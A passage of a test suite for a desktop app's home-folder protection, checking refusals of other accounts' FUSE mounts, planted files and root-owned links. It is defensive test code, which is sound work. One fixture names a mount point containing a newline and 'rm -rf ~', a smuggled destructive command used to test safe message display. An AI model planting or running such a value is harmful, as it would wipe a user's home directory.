        `Another account mounted its own files at ${streams} in your Cowork folder, which neither a delete nor a chown changes. Unmount it, or ask an administrator to, then start Cowork again. Another account owns ${planted} in your Cowork folder, or can change it or what it leads to. Have an administrator check it and replace any unsafe entry with a private copy, then start Cowork again. Remove unsafe links without following them`,
      );
    });

    /* Each mount top past the names the message gives is still a mount top,
     * which neither a delete nor a chown changes. */
    it('says to unmount every such top, those past the names it gives included, and gives the delete advice only for the other entries', async () => {
      write(marker(), 0o600, MARKER_BODY);
      const tops = Array.from({ length: NAMED_ENTRIES_CAP + 2 }, (_, index) => folder(path.join(home, `m${index}`), 0o700));
      control.mountInfo = tops.map((top) => fuseLine(top, theirs())).join('');

      const named = tops.slice(0, NAMED_ENTRIES_CAP);
      const started = startRefusalOfHome(home, LINUX);
      expect(started).toMatchObject({ refusal: 'another-owner-in-home', named: { entries: named, count: tops.length, mounts: { entries: named, count: tops.length } } });
      expect(started?.message).toBe(`Another account mounted its own files at ${named.join(', ')} and 2 more in your Cowork folder, which neither a delete nor a chown changes. Unmount them, or ask an administrator to, then start Cowork again`);

      fs.rmSync(marker());
      const planted = write(path.join(home, 'planted.txt'), 0o644);
      control.ownedByAnotherAccount = new Set([planted]);
      const result = await tightenHomeOnce(home, LINUX);
      expect(result).toMatchObject({ kind: 'refused', named: { entries: named, count: tops.length + 1, mounts: { entries: named, count: tops.length } } });
      const message = result.kind === 'refused' ? new PrivateFolderError('another-owner-in-home', tops[0], { named: result.named }).message : '';
      expect(message).toBe(
        `Another account mounted its own files at ${named.join(', ')} and 2 more in your Cowork folder, which neither a delete nor a chown changes. Unmount them, or ask an administrator to, then start Cowork again. Another account owns 1 more entry in your Cowork folder, or can change it or what it leads to. Have an administrator check it and replace any unsafe entry with a private copy, then start Cowork again. Remove unsafe links without following them`,
      );
    });

    /* A mount top is a name another account chose, which can hold a newline,
     * and the refusal is one message: it shows each name in one line, as the
     * start gate does, and keeps each as it is. */
    it('shows each top it names in one line, in a refusal of a home that holds them and in one of a home that is one', () => {
      write(marker(), 0o600, MARKER_BODY);
      const top = path.join(home, 'm\nrm -rf ~\t');
      control.mountInfo = fuseLine(top.replaceAll('\n', '\\012').replaceAll('\t', '\\011').replaceAll(' ', '\\040'), theirs());

      const started = startRefusalOfHome(home, LINUX);
      expect(started).toMatchObject({ refusal: 'another-owner-in-home', entry: top, named: { entries: [top], count: 1, mounts: { entries: [top], count: 1 } } });
      expect(started?.message).toBe(`Another account mounted its own files at ${home}/m?rm -rf ~? in your Cowork folder, which neither a delete nor a chown changes. Unmount it, or ask an administrator to, then start Cowork again`);

      const pinned = refusalOfHome(top, LINUX);
      expect(pinned).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
      expect(pinned?.message).toContain(`Another account's FUSE mount at ${home}/m?rm -rf ~? sits at`);
      expect(pinned?.message).not.toContain('sudo umount');
      expect(pinned?.message).not.toMatch(/[\n\t]/);
    });

    /* The second line reads the table as the gate does (`mountTableText`), so
     * a byte of a top that is in no valid UTF-8 sequence names that top, and
     * shows as `?`, as at the gate. */
    it('names a top that holds a byte in no valid UTF-8 sequence, and shows that byte as ?, in the pass, the start and a pin', async () => {
      folder(home, 0o700);
      const top = `${home}/x\udcff`;
      control.mountInfo = Buffer.concat([Buffer.from(`36 25 0:50 / ${home}/x`), Buffer.from([0xff]), Buffer.from(` rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${theirs()},group_id=0,allow_other\n`)]);

      expect(await tightenHomeOnce(home, LINUX)).toEqual(mountsRefusedFor([top]));
      const started = startRefusalOfHome(home, LINUX);
      expect(started).toMatchObject({ refusal: 'another-owner-in-home', entry: top });
      expect(started?.message).toBe(`Another account mounted its own files at ${home}/x? in your Cowork folder, which neither a delete nor a chown changes. Unmount it, or ask an administrator to, then start Cowork again`);
      const pinned = refusalOfHome(top, LINUX);
      expect(pinned).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
      expect(pinned?.message).toContain(`Another account's FUSE mount at ${home}/x? sits at`);
      expect(pinned?.message).not.toContain('sudo umount');
    });

    /* A new mount is made after the walk first read the table. */
    it('names such a top first, and says to unmount it, where the walk finds it after the entries the message names', async () => {
      const planted = Array.from({ length: NAMED_ENTRIES_CAP }, (_, index) => write(path.join(home, `planted-${index}.txt`), 0o644));
      control.ownedByAnotherAccount = new Set(planted);
      const late = folder(path.join(home, 'shared', 'late'), 0o700);
      control.onAnotherDevice.add(late);
      control.mountInfo = () => (control.lstatCalls.includes(late) ? fuseLine(late, theirs()) : '');

      const result = await tightenHomeOnce(home, LINUX);

      expect(result).toMatchObject({ kind: 'refused', entry: late, named: { count: NAMED_ENTRIES_CAP + 1, mounts: { entries: [late], count: 1 } } });
      const named = result.kind === 'refused' ? result.named! : { entries: [], count: 0 };
      expect(named.entries).toHaveLength(NAMED_ENTRIES_CAP);
      expect(new PrivateFolderError('another-owner-in-home', late, { named }).message).toContain(`Unmount it, or ask an administrator to, then start Cowork again. Another account owns ${named.entries.slice(1).join(', ')} and 1 more in your Cowork folder`);
    });

    /* That daemon's `.env` would outlast the mount, once the import copied it
     * into the user's own home. Boot's tighten of `~/.anton`, which runs
     * first, would ask that daemon for each lookup, and rewrite a `.env` with
     * a second name there. */
    it('imports no legacy .env from a ~/.anton that is itself its top, tightens nothing there, and says so', async () => {
      const legacy = folder(path.join(root, '.anton'), 0o700);
      const env = write(path.join(legacy, '.env'), 0o644, 'DEV_MODE=live\n');
      fs.linkSync(env, path.join(root, 'env-second-name'));
      control.mountInfo = fuseLine(legacy, theirs());
      control.syncLookupsFail = new Set([legacy]);

      expect(await migrateLegacyHomeInto('prod', home, legacy, { ...LINUX, packaged: true })).toBeNull();

      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.existsSync(path.join(home, '.env'))).toBe(false);
      expect(fs.statSync(env).nlink).toBe(2);
      expect(fs.statSync(env).mode & 0o777).toBe(0o644);
      const events = diagnostics.diagnostic.mock.calls.map(([, , event]) => event);
      expect(events).toContain('private_files_left_a_legacy_home_another_account_owns');
      expect(events).toContain('cowork_home_did_not_import_the_legacy_env_which_is_a_link_or_another_accounts');
    });

    it.each([
      ['below its top', () => {
        const mounted = folder(path.join(root, 'srv', 'shared'), 0o700);
        return { mounted, at: folder(path.join(mounted, 'cowork'), 0o700) };
      }],
      ['behind the user’s own link into it', () => {
        const mounted = folder(path.join(root, 'srv', 'shared'), 0o700);
        const at = path.join(root, 'linked-home');
        fs.symlinkSync(folder(path.join(mounted, 'cowork'), 0o700), at);
        return { mounted, at };
      }],
    ])('refuses a home that sits %s, at every pin, the start and the pass, and reads and writes no file there, before any lookup there', async (_case, arrange) => {
      const { mounted, at } = arrange();
      const env = write(path.join(at, '.env'), 0o600, 'DEV_MODE=live\n');
      control.mountInfo = fuseLine(mounted, theirs());
      control.syncLookupsFail = new Set([mounted, path.join(mounted, 'cowork'), path.join(mounted, 'cowork', '.env')]);
      failsLookupsOf(mounted, path.join(mounted, 'cowork'));

      expect(() => pinPrivateDir(at, LINUX)).toThrow(`Another account's FUSE mount at ${mounted}`);
      expect(refusalOfHome(at, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: mounted });
      expect(startRefusalOfHome(at, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: mounted });
      expect(await homePassIsDone(at, LINUX)).toBe(false);
      expect(await toolEnvironmentRefusal(at, { ...LINUX, limitMs: 5_000 })).toMatchObject({ refusal: 'others-fuse-mount', entry: mounted });
      expect(await tightenHomeOnce(at, LINUX)).toEqual(homeOnMountRefused(mounted));
      expect(readOwnTextFileSync(env, LINUX)).toBeNull();
      await expect(asLinuxProcess(() => writePrivateFileSync(env, 'ANTON_API_KEY=secret\n'))).rejects.toThrow(`Another account's FUSE mount at ${mounted}`);
      expect(control.syncLookups).toEqual([]);
    });

    it('reads no file that is the user’s own link to a file below its top', async () => {
      const mounted = folder(path.join(root, 'srv', 'shared'), 0o700);
      const env = path.join(folder(home, 0o700), '.env');
      fs.symlinkSync(write(path.join(mounted, 'env'), 0o600, 'DEV_MODE=live\n'), env);
      control.mountInfo = fuseLine(mounted, theirs());

      expect(readOwnTextFileSync(env, LINUX)).toBeNull();
      expect(warnings(SKIPPED)).toHaveLength(1);
    });

    it('reads a file as before, looking no name up for the table, while the table lists no FUSE mount another account could have made', async () => {
      const env = write(path.join(home, '.env'), 0o600, 'ANTON_TERMS_CONSENT=true\n');
      control.mountInfo = fuseLine(home, process.getuid!());

      expect(readOwnTextFileSync(env, LINUX)).toBe('ANTON_TERMS_CONSENT=true\n');
      expect(control.readlinks).toEqual([]);
      expect(control.mountInfoReads).toBe(1);
    });

    /* On a computer another person is signed in to, the table always lists
     * that person's desktop mounts, which no file of the user's sits in. */
    it('reads a file as before, and the account directory not at all, where the table lists only another person’s desktop mounts elsewhere', async () => {
      const env = write(path.join(home, '.env'), 0o600, 'ANTON_TERMS_CONSENT=true\n');
      control.mountInfo = fuseLine(desktopMountElsewhere(theirs()), theirs()) + fuseLine(desktopMountElsewhere(theirs(), 'doc'), theirs());

      expect(readOwnTextFileSync(env, LINUX)).toBe('ANTON_TERMS_CONSENT=true\n');
      await asLinuxProcess(() => writePrivateFileSync(path.join(home, 'state.json'), '{}'));
      expect(fs.readFileSync(path.join(home, 'state.json'), 'utf8')).toBe('{}');
      expect(execFileSync.mock.calls.filter(([cmd]) => String(cmd).endsWith('/getent'))).toEqual([]);
    });

    /* Another person's desktop mounts sit in the table on every multi-user
     * computer, and no pass or judgment of the home meets them. */
    it('reads the account directory for no pass, judgment, pin or start where the table lists only another person’s desktop mounts elsewhere', async () => {
      linuxAccounts({});
      write(path.join(home, 'accounts', 'a', 'streams', 's.json'), 0o644);
      write(path.join(home, 'uv', 'tools', 'cowork-server', 'bin', 'cowork-server'), 0o755);
      write(path.join(home, 'uv', 'tools', '.lock'), 0o666, '');
      control.mountInfo = fuseLine(desktopMountElsewhere(theirs()), theirs()) + fuseLine(desktopMountElsewhere(theirs(), 'doc'), theirs());
      const getent = () => [...execFile.mock.calls, ...execFileSync.mock.calls].filter(([cmd]) => String(cmd).endsWith('/getent'));

      pinPrivateDir(home, LINUX);
      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toBeNull();
      expect(startRefusalOfHome(home, LINUX)).toBeNull();

      expect(getent()).toEqual([]);
      expect(fs.existsSync(path.join(home, 'uv', 'tools', 'cowork-server'))).toBe(true);
      expect(modeOf(path.join(home, 'uv', 'tools', '.lock'))).toBe(0o600);
    });

    /* A mount made after the pass read the table, or one whose daemon never
     * answers the pass's look, as below a folder an older build left open. */
    it('refuses the start for a mount in the home the pass has not named, by the table read at the start', async () => {
      const streams = folder(path.join(home, 'accounts', 'a', 'streams'), 0o700);
      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
      control.mountInfo = fuseLine(streams, theirs());
      failsLookupsOf(streams);

      expect(startRefusalOfHome(home, LINUX)).toMatchObject({ refusal: 'another-owner-in-home', entry: streams, named: { entries: [streams], count: 1 } });
      expect(refusalOfHome(home, LINUX)).toBeNull();
      expect(() => pinPrivateDir(home, LINUX)).not.toThrow();
    });

    /* The writers and readers judge a file by the same rule as the gate. In
     * a folder that holds such a top as one of its entries, a file the
     * folder lists byte for byte is that file, and is read and written,
     * while a file not made yet there may be another spelling of the top's
     * own name, so it is neither read nor written. A folder that holds such
     * a top only further down is walked as before, so a new file there, or
     * a new account root beside the one that holds the mount, is written. */
    it('writes a file the folder lists beside a mount in the home made after the gate, but no file that folder doesn’t list yet, while a new file or account root in a folder that holds the mount only further down is written', async () => {
      const account = folder(path.join(home, 'accounts', 'a'), 0o700);
      const streams = folder(path.join(account, 'streams'), 0o700);
      write(path.join(account, 'state.json'), 0o600, '{}');
      control.mountInfo = fuseLine(streams, theirs());
      control.syncLookupsFail = new Set([streams]);

      await asLinuxProcess(() => writePrivateFileSync(path.join(account, 'state.json'), '{"a":1}'));
      expect(fs.readFileSync(path.join(account, 'state.json'), 'utf8')).toBe('{"a":1}');
      expect(readOwnTextFileSync(path.join(account, 'state.json'), LINUX)).toBe('{"a":1}');
      await expect(asLinuxProcess(() => writePrivateFileSync(path.join(account, 'new-record.json'), '{}'))).rejects.toThrow(`Another account's FUSE mount at ${streams}`);
      expect(readOwnTextFileSync(path.join(account, 'new-record.json'), LINUX)).toBeNull();
      await expect(asLinuxProcess(() => writeActiveOrgSync(path.join(home, 'accounts', 'b'), 'org-1'))).resolves.toBeUndefined();
      expect(JSON.parse(fs.readFileSync(path.join(home, 'accounts', 'b', 'active-org.json'), 'utf8'))).toEqual({ orgId: 'org-1' });
      await asLinuxProcess(() => writePrivateFileSync(path.join(home, 'accounts', 'new-record.json'), '{}'));
      expect(fs.readFileSync(path.join(home, 'accounts', 'new-record.json'), 'utf8')).toBe('{}');
      expect(fs.readdirSync(account).sort()).toEqual(['state.json', 'streams']);
      expect(control.syncLookups).toEqual([]);
    });

    /* Boot lists each channel's home before it pins any, and that account's
     * daemon would answer a look at whether the home is there as it likes,
     * or never. Each other channel's home, which isn't there, sits in the
     * folder that holds that top, at a name its listing doesn't show, which
     * a lookup may take to that top (`topNameMayReach`), so boot lists it
     * and its pin refuses it too, naming that top: one refusal for each
     * channel's home. */
    it('lists at boot a channel home that is itself its top without any lookup of it, and its pin refuses it', () => {
      // The table names a mount only on an entry that is there.
      const prodHome = folder(path.join(root, '.cowork'), 0o700);
      control.mountInfo = fuseLine(prodHome, theirs());
      control.syncLookupsFail = new Set([prodHome]);
      const before = { HOME: process.env.HOME, override: process.env.COWORK_DEV_HOME };
      process.env.HOME = root;
      delete process.env.COWORK_DEV_HOME;
      try {
        expect(pinPrivateHomes(LINUX)).toEqual([]);
      } finally {
        process.env.HOME = before.HOME;
        if (before.override !== undefined) process.env.COWORK_DEV_HOME = before.override;
      }

      expect(control.syncLookups).toEqual([]);
      const pinRefusals = diagnostics.diagnostic.mock.calls.filter(([, , event]) => event === 'cowork_home_could_not_pin_a_home_to_its_owner');
      expect(pinRefusals.map(([, , , , err]) => err)).toEqual(BUILD_KINDS.map(() => expect.objectContaining({ refusal: 'others-fuse-mount', entry: prodHome })));
    });

    /* The verdict on `uv` runs only while the home's marker is missing, and
     * a marker an earlier build wrote, or a home the user opened after its
     * pin, would let the sidecar start from an interpreter that account's
     * daemon serves. */
    it.each([
      ['at the home’s uv', 'uv'],
      ['below the home’s uv', path.join('uv', 'tools', 'cowork-server', 'bin')],
    ])('refuses the start for a mount %s in a home whose marker shows, by the table read at the start', async (_case, at) => {
      const mounted = folder(path.join(home, at), 0o700);
      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
      control.mountInfo = fuseLine(mounted, theirs());

      expect(await homePassIsDone(home, LINUX)).toBe(true);
      expect(startRefusalOfHome(home, LINUX)).toMatchObject({ refusal: 'another-owner-in-home', entry: mounted, named: { entries: [mounted], count: 1 } });
      expect(refusalOfHome(home, LINUX)).toBeNull();
    });

    it.each([
      ['below a uv the pass moved out of the way, which it never enters', () => folder(path.join(home, '.cowork-discarded-uv-20261101T000000.000Z', 'tools'), 0o700)],
      ['below the home’s .moved-aside, which the pass never enters', () => folder(path.join(home, MOVED_ASIDE_DIR, 'x'), 0o700)],
      ['outside the home', () => folder(path.join(root, 'elsewhere'), 0o700)],
    ])('leaves the start to the rest of its checks for a mount %s', (_case, arrange) => {
      folder(home, 0o700);
      control.mountInfo = fuseLine(arrange(), theirs());

      expect(startRefusalOfHome(home, LINUX)).toBeNull();
    });
  });

  it('never enters .moved-aside, so what an earlier pass moved there stays as it is', async () => {
    const earlier = write(path.join(home, MOVED_ASIDE_DIR, '20261101T000000.000Z', 'planted.txt'), 0o666);
    fs.chmodSync(path.join(home, MOVED_ASIDE_DIR), 0o700);
    control.ownedByAnotherAccount = new Set([earlier]);

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

    expect(modeOf(earlier)).toBe(0o666);
    expect(control.lstatCalls.filter((entry) => entry.startsWith(path.join(home, MOVED_ASIDE_DIR, path.sep)))).toEqual([]);
  });

  /* The sidecar's start stops waiting for this pass after three minutes, and
   * the Code workspaces under coding/ and the tool environment under uv/ can
   * hold more entries than the rest of the home, so what the store roots hold,
   * which cowork-server reads, is judged first, and the home is refused, for
   * the start too, before the pass lists either. */
  it('refuses the home for what another account left at the store roots before it lists coding/ or uv/, under the home and an account root alike', async () => {
    const planted = [
      write(path.join(home, 'files', 'upload.txt'), 0o644, 'planted'),
      write(path.join(home, 'accounts', 'a', 'projects', 'p', 'skills', 'x', 'SKILL.md'), 0o644, 'planted'),
    ];
    control.ownedByAnotherAccount = new Set(planted);
    write(path.join(home, 'coding', 'task-1', 'README.md'), 0o644);
    write(path.join(home, 'accounts', 'a', 'coding', 'task-2', 'README.md'), 0o644);
    write(path.join(home, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o644);
    write(path.join(home, 'projects', 'p', 'notes.md'), 0o644);
    const inode = (entry: string) => fs.statSync(entry).ino;
    const deferred = new Set([path.join(home, 'coding'), path.join(home, 'accounts', 'a', 'coding'), path.join(home, 'uv')].map(inode));
    const storeRootFolders = new Set([path.join(home, 'files'), path.join(home, 'projects'), path.join(home, 'accounts', 'a', 'projects', 'p', 'skills')].map(inode));
    const listed: ('deferred' | 'store-root')[] = [];
    let reached!: () => void;
    const atFirstDeferred = new Promise<void>((resolve) => {
      reached = resolve;
    });
    let release!: () => void;
    const held = new Promise<void>((resolve) => {
      release = resolve;
    });
    const readdir = fs.promises.readdir;
    vi.spyOn(fs.promises, 'readdir').mockImplementation((async (...args: Parameters<typeof fs.promises.readdir>) => {
      const ino = fs.statSync(String(args[0])).ino;
      if (deferred.has(ino)) {
        if (!listed.includes('deferred')) {
          reached();
          await held;
        }
        listed.push('deferred');
      } else if (storeRootFolders.has(ino)) {
        listed.push('store-root');
      }
      return readdir(...args);
    }) as typeof fs.promises.readdir);

    const pass = tightenHomeOnce(home, LINUX);
    await atFirstDeferred;
    // The walk is held at the first of those folders, and the home is already refused, naming both entries.
    expect(startRefusalOfHome(home)).toMatchObject({ refusal: 'another-owner-in-home', named: { count: 2 } });
    expect([...startRefusalOfHome(home)!.named.entries].sort()).toEqual([...planted].sort());
    expect(refusalOfHome(home)).toBeNull();
    release();

    expect(await pass).toMatchObject({ kind: 'refused', refusal: 'another-owner-in-home', named: { count: 2 } });
    // uv is listed twice, once to judge it and once to walk it.
    expect(listed).toEqual(['store-root', 'store-root', 'store-root', 'deferred', 'deferred']);
    expect(planted.map((entry) => fs.readFileSync(entry, 'utf8'))).toEqual(['planted', 'planted']);
    expect(modeOf(path.join(home, 'coding', 'task-1', 'README.md'))).toBe(0o644);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
  });

  /* Only root can make an entry root owns, and root can already read the
   * home: a Docker bind mount or an earlier sudo run leaves one, as in a
   * checkout's build folder. */
  it('leaves an entry root owns where it is, in coding/ and in the home, and refuses the home by another account’s entry alone', async () => {
    const rootsFolder = folder(path.join(home, 'coding', 'task-1', 'repo', 'build'), 0o755);
    const belowRoots = write(path.join(rootsFolder, 'out.o'), 0o644);
    const rootsFile = write(path.join(home, 'root-made.log'), 0o644);
    const theirs = write(path.join(home, 'planted.txt'), 0o644);
    control.ownedByRoot = new Set([rootsFolder, belowRoots, rootsFile]);
    control.ownedByAnotherAccount = new Set([theirs]);
    // As root's file refuses the user's chmod.
    control.failChmodFor = { entry: rootsFile, code: 'EPERM' };

    expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([theirs]));

    expect([fs.existsSync(rootsFolder), fs.existsSync(belowRoots), fs.existsSync(rootsFile), fs.existsSync(theirs)]).toEqual([true, true, true, true]);
    fs.rmSync(theirs);
    control.ownedByAnotherAccount = new Set();
    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
  });

  /* On macOS any account can give root's file a second name in a folder it
   * can write, as an older build left the home, so only one name shows that
   * root made it. The file read through that name would be root's bytes,
   * which another account picked. */
  it('refuses the home for root’s file with a second name, as another account’s entry, and walks root’s one-name file and folder as the user’s', async () => {
    const second = hardLink(0o644, path.join(home, 'projects', 'p', 'skills', 'x', 'SKILL.md')).inside;
    const rootsFile = write(path.join(home, 'root-made.log'), 0o644);
    const rootsFolder = folder(path.join(home, 'build'), 0o755);
    control.ownedByRoot = new Set([second, rootsFile, rootsFolder]);

    expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([second]));
    expect(modeOf(second)).toBe(0o644);
  });

  /* Where Linux protects hard links (`fs.protected_hardlinks=1`), no other
   * account can link a file it can't write, so a second name of root's file
   * no one else can write is one only root can have made, and is root's; one
   * of a file others can write is still another account's. */
  it.each([
    ['takes as root’s', 'no one else can write', 0o644, false],
    ['refuses the home for', 'others can write', 0o666, true],
  ])('%s a second name of root’s file %s where Linux protects hard links', async (_verb, _case, mode, refused) => {
    control.protectedHardlinks = '1';
    const second = hardLink(mode, path.join(home, 'projects', 'p', 'notes.md')).inside;
    control.ownedByRoot = new Set([second]);
    // As root's file refuses the user's chmod.
    control.failChmodFor = { entry: second, code: 'EPERM' };

    const result = await tightenHomeOnce(home, LINUX);

    if (refused) expect(result).toEqual(refusedFor([second]));
    else expect(result).toMatchObject({ kind: 'tightened' });
    expect([modeOf(second), fs.lstatSync(second).nlink]).toEqual([mode, 2]);
  });

  /* As anton's check of `~/.anton` passes such a folder over: a `sudo` run
   * can leave one at 0751. */
  it.each([
    ['search but not list', 0o711],
    ['list but not search', 0o744],
  ])('passes over a folder of root’s the user can %s, names it in a warning, and records the marker', async (_case, mode) => {
    const partial = folder(path.join(home, 'build'), mode);
    control.ownedByRoot = new Set([partial]);

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 1 });

    expect(modeOf(partial)).toBe(mode);
    expect(warnings('private_files_left_entries_root_owns_that_the_user_cannot_read')[0][4]).toEqual({ count: 1, entries: ['build'] });
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
  });

  /* A link of root's with a second name, which Linux makes from a link
   * itself. macOS's link() makes a second name of what the link leads to. */
  it.runIf(process.platform === 'linux')('refuses the home for root’s link with a second name, and takes root’s one-name link to the user’s file as the user’s', async () => {
    const target = write(path.join(root, 'outside.txt'), 0o644);
    const oneName = path.join(home, 'one-name');
    fs.symlinkSync(target, oneName);
    const original = path.join(root, 'link');
    fs.symlinkSync(target, original);
    const second = path.join(home, 'second-name');
    fs.linkSync(original, second);
    expect([fs.lstatSync(second).isSymbolicLink(), fs.lstatSync(second).nlink]).toEqual([true, 2]);
    control.ownedByRoot = new Set([oneName, second]);

    expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([second]));
    expect(modeOf(target)).toBe(0o644);
  });

  /* `sudo` can leave a 0600 file of root's in the home. The user can't read
   * it, so nothing reaches Cowork from it: the pass leaves it, names it in a
   * warning, and the home stays usable. */
  it('leaves a file and a folder of root’s the user can’t read as they are, names them in a warning, and records the marker', async () => {
    const unread = write(path.join(home, 'root-only.env'), 0o600, 'ROOT=1');
    const unlisted = folder(path.join(home, 'data-vault'), 0o700);
    const db = write(path.join(home, 'cowork.db'), 0o644);
    control.ownedByRoot = new Set([unread, unlisted]);

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 2 });

    expect(modeOf(db)).toBe(0o600);
    const left = warnings('private_files_left_entries_root_owns_that_the_user_cannot_read');
    expect(left).toHaveLength(1);
    expect(left[0][4]).toEqual({ count: 2, entries: expect.arrayContaining(['root-only.env', 'data-vault']) });
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
  });

  /* A sudo run can leave root's link in the home, and under an older build
   * another account could rename one of root's links into it. A reader that
   * follows the link reads what it leads to, so the pass takes root's link
   * by that, as anton takes one in `~/.anton`. */
  it.each([
    ['the user’s own file', () => write(path.join(root, 'mine.txt'), 0o600)],
    // As lib64 leads to lib in an environment a sudo run made.
    ['root’s own folder no one else can write', () => {
      const rootsFolder = folder(path.join(root, 'lib'), 0o755);
      control.ownedByRoot.add(rootsFolder);
      return rootsFolder;
    }],
  ])('takes root’s one-name link to %s as the user’s, and records the marker', async (_case, make) => {
    const link = path.join(folder(path.join(home, 'build'), 0o700), 'lib64');
    fs.symlinkSync(make(), link);
    control.ownedByRoot.add(link);

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

    expect(fs.lstatSync(link).isSymbolicLink()).toBe(true);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
  });

  it('refuses the home for root’s one-name link to a folder another account owns and can write, as another account’s entry, and leaves the link as it is', async () => {
    const theirs = folder(path.join(root, 'theirs'), 0o777);
    control.ownedByAnotherAccount.add(theirs);
    const link = path.join(folder(path.join(home, 'sessions'), 0o700), 's1');
    fs.symlinkSync(theirs, link);
    control.ownedByRoot.add(link);

    expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));

    expect(fs.lstatSync(link).isSymbolicLink()).toBe(true);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
  });

  /* Every folder on its way passed, and no other account can write what it
   * reaches, if it reaches anything, so refusing the home would stop the use
   * without stopping any harm: the pass leaves it, names it with the command
   * that makes it the user's, and records the marker. */
  it.each([
    ['root’s file the user can’t read', () => {
      const rootsFile = write(path.join(root, 'root-only.env'), 0o600);
      control.ownedByRoot.add(rootsFile);
      return rootsFile;
    }],
    ['root’s file its group can write, whose group holds only the user and an administrator', () => {
      const rootsFile = write(path.join(root, 'group.env'), 0o664);
      control.ownedByRoot.add(rootsFile);
      linuxAccounts({ team: ['ops'], teamGid: fs.statSync(rootsFile).gid, admins: [{ name: 'ops', uid: process.getuid!() + 1 }] });
      return rootsFile;
    }],
    // As python.org's root:admin framework folders on macOS.
    ['root’s 0775 folder whose group holds only an administrator', () => {
      const rootsFolder = folder(path.join(root, 'framework'), 0o775);
      control.ownedByRoot.add(rootsFolder);
      linuxAccounts({ team: ['ops'], teamGid: fs.statSync(rootsFolder).gid, admins: [{ name: 'ops', uid: process.getuid!() + 1 }] });
      return rootsFolder;
    }],
    ['nothing, in a folder no other account can write', () => path.join(root, 'missing')],
    ['a name below a file, in a folder no other account can write', () => path.join(write(path.join(root, 'plain.txt'), 0o600), 'below')],
    ['root’s 0644 pipe, which is neither a file nor a folder', () => rootsPipe(path.join(root, 'pipe'))],
  ])('passes over root’s one-name link to %s, names it in a warning with the command that makes it the user’s, and records the marker', async (_case, make) => {
    const link = path.join(folder(home, 0o700), 'root.env');
    fs.symlinkSync(make(), link);
    control.ownedByRoot.add(link);

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 1 });

    expect(fs.lstatSync(link).isSymbolicLink()).toBe(true);
    expect(warnings('private_files_left_entries_root_owns_that_the_user_cannot_read')[0].slice(3)).toEqual([ROOTS_LEFT_MESSAGE, { count: 1, entries: ['root.env'] }]);
    expect(warnings(FOREIGN_EVENT)).toEqual([]);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
  });

  /* The sidecar and anton read the home's entries by their path, through
   * such a link too, so passing it over would let them read what another
   * account writes there, at every later launch, since the marker would
   * stand: the pass refuses the home for it, as for another account's entry,
   * and leaves the link as it is. */
  it.each([
    ['root’s folder others can write, as /tmp', () => {
      const shared = folder(path.join(root, 'shared'), 0o1777);
      control.ownedByRoot.add(shared);
      return shared;
    }],
    ['root’s file others can write', () => {
      const rootsFile = write(path.join(root, 'shared.md'), 0o666);
      control.ownedByRoot.add(rootsFile);
      return rootsFile;
    }],
    ['root’s file its group can write, whose group holds another account', () => {
      const rootsFile = write(path.join(root, 'group.md'), 0o664);
      control.ownedByRoot.add(rootsFile);
      linuxAccounts({ team: ['mallory'], teamGid: fs.statSync(rootsFile).gid });
      return rootsFile;
    }],
    ['root’s file its group can write, whose members can’t be read', () => {
      const rootsFile = write(path.join(root, 'group.md'), 0o664);
      control.ownedByRoot.add(rootsFile);
      execFile.mockImplementation((cmd: string, _args: string[], _opts: unknown, cb: (err: Error | null) => void) => cb(new Error(`not found: ${cmd}`)));
      return rootsFile;
    }],
    ['root’s device others can write, as /dev/null', () => '/dev/null'],
    ['root’s pipe others can write', () => {
      const pipe = rootsPipe(path.join(root, 'pipe'));
      fs.chmodSync(pipe, 0o666);
      return pipe;
    }],
  ])('refuses the home for root’s one-name link to %s, as another account’s entry, and leaves the link as it is', async (_case, make) => {
    const link = path.join(folder(path.join(home, 'projects'), 0o700), 'notes.md');
    fs.symlinkSync(make(), link);
    control.ownedByRoot.add(link);

    expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));

    expect(fs.lstatSync(link).isSymbolicLink()).toBe(true);
    expect(warnings('private_files_left_entries_root_owns_that_the_user_cannot_read')).toEqual([]);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
  });

  /* A venv a sudo run made links bin/python3 to python3.12, and that to the
   * interpreter, and a relative link can climb out of its folder. */
  describe('how root’s link is resolved', () => {
    let build: string;
    let rootsFile: string;
    beforeEach(() => {
      build = folder(path.join(home, 'build'), 0o700);
      rootsFile = write(path.join(root, 'lib.py'), 0o644);
      control.ownedByRoot.add(rootsFile);
    });
    const rootsLink = (entry: string, target: string) => {
